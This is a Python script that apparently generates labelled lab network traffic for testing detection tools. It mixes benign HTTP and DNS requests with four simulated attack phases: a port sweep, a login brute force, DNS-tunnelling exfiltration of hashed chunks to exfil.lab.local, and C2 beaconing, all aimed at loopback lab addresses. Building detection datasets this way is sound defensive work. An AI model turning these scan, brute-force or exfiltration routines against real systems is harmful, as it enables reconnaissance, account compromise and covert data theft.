#!/usr/bin/env python3
"""Deterministic local traffic generator (benign + 4 labeled attack phases)."""
import hashlib
import http.client
import json
import os
import random
import socket
import struct
import time

TARGET_IP = os.environ.get("TARGET_IP", "127.0.0.10")
MY_IP = os.environ.get("MY_IP", "127.0.0.21")
SEED = int(os.environ.get("LAB_SEED", "42"))
MODE = os.environ.get("GEN_MODE", "benign")  # benign | attack
DURATION = int(os.environ.get("DURATION_SEC", "45"))
OUT_GT = os.environ.get("GROUND_TRUTH_PATH", "/data/ground_truth.json")


def send_dns_query(domain: str, tid: int):
    header = struct.pack(">HHHHHH", tid & 0xFFFF, 0x0100, 1, 0, 0, 0)
    qname = b"".join(bytes([len(p)]) + p.encode("ascii") for p in domain.split(".")) + b"\x00"
    packet = header + qname + struct.pack(">HH", 1, 1)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind((MY_IP, 0))
    sock.settimeout(0.5)
    try:
        sock.sendto(packet, (TARGET_IP, 53))
        sock.recvfrom(512)
    except OSError:
        pass
    finally:
        sock.close()


def http_req(path: str, method: str = "GET", body: bytes | None = None):
    conn = http.client.HTTPConnection(TARGET_IP, 8080, timeout=1.5, source_address=(MY_IP, 0))
    headers = {"Host": "app.lab.local", "User-Agent": "lab-client/1.0"}
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        conn.request(method, path, body=body, headers=headers)
        resp = conn.getresponse()
        resp.read()
    except Exception:
        pass
    finally:
        conn.close()


def run_benign(client_id: int):
    rng = random.Random(SEED + client_id * 101)
    paths = ["/", "/api/status", "/assets/app.js", "/assets/style.css"]
    domains = ["app.lab.local", "cdn.lab.local", "api.lab.local", "docs.lab.local", "mail.lab.local"]
    t_end = time.time() + DURATION
    tid = client_id * 1000
    while time.time() < t_end:
        action = rng.random()
        if action < 0.55:
            http_req(rng.choice(paths))
        elif action < 0.65:
            cred = b"user=valid_user" if rng.random() < 0.85 else b"user=typo_user"
            http_req("/login", method="POST", body=cred)
        else:
            tid += 1
            send_dns_query(rng.choice(domains), tid)
        time.sleep(rng.uniform(0.30, 1.00))


def run_attack():
    rng = random.Random(SEED + 999)
    phases = []

    # Warmup benign traffic (3s)
    time.sleep(2.5)

    # Phase 1: Port scan (TCP connect sweep across 36 ports on TARGET_IP)
    t0 = time.time()
    for port in range(8050, 8086):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind((MY_IP, 0))
        s.settimeout(0.08)
        try:
            s.connect((TARGET_IP, port))
        except OSError:
            pass
        finally:
            s.close()
        time.sleep(0.05)
    t1 = time.time()
    phases.append({"label": "port_scan", "src_ip": MY_IP, "start_ts": t0, "end_ts": t1})
    time.sleep(4.0)

    # Phase 2: HTTP brute-force login (30 failed POST /login -> HTTP 401)
    t0 = time.time()
    for i in range(30):
        http_req("/login", method="POST", body=f"user=admin&pass=guess{i}".encode())
        time.sleep(0.15)
    t1 = time.time()
    phases.append({"label": "brute_force", "src_ip": MY_IP, "start_ts": t0, "end_ts": t1})
    time.sleep(4.0)

    # Phase 3: DNS tunneling-like exfiltration (28 high-entropy long subdomains)
    t0 = time.time()
    for i in range(28):
        chunk = hashlib.sha256(f"secret-record-{SEED}-{i}".encode()).hexdigest()[:44]
        send_dns_query(f"{chunk}.exfil.lab.local", 5000 + i)
        time.sleep(0.18)
    t1 = time.time()
    phases.append({"label": "dns_exfil", "src_ip": MY_IP, "start_ts": t0, "end_ts": t1})
    time.sleep(4.0)

    # Phase 4: C2 beaconing (20 regular-interval HTTP GET /beacon every 0.75s, tiny jitter)
    t0 = time.time()
    for i in range(20):
        http_req(f"/beacon?seq={i}&id=implant01")
        time.sleep(0.75 + rng.uniform(-0.015, 0.015))
    t1 = time.time()
    phases.append({"label": "c2_beacon", "src_ip": MY_IP, "start_ts": t0, "end_ts": t1})

    with open(OUT_GT, "w", encoding="utf-8") as f:
        json.dump({"seed": SEED, "target_ip": TARGET_IP, "phases": phases}, f, indent=2)
    print("Attack phases complete; ground truth written to", OUT_GT, flush=True)


if __name__ == "__main__":
    time.sleep(1.5)
    if MODE == "attack":
        run_attack()
    else:
        cid = int(os.environ.get("CLIENT_ID", "1"))
        run_benign(cid)
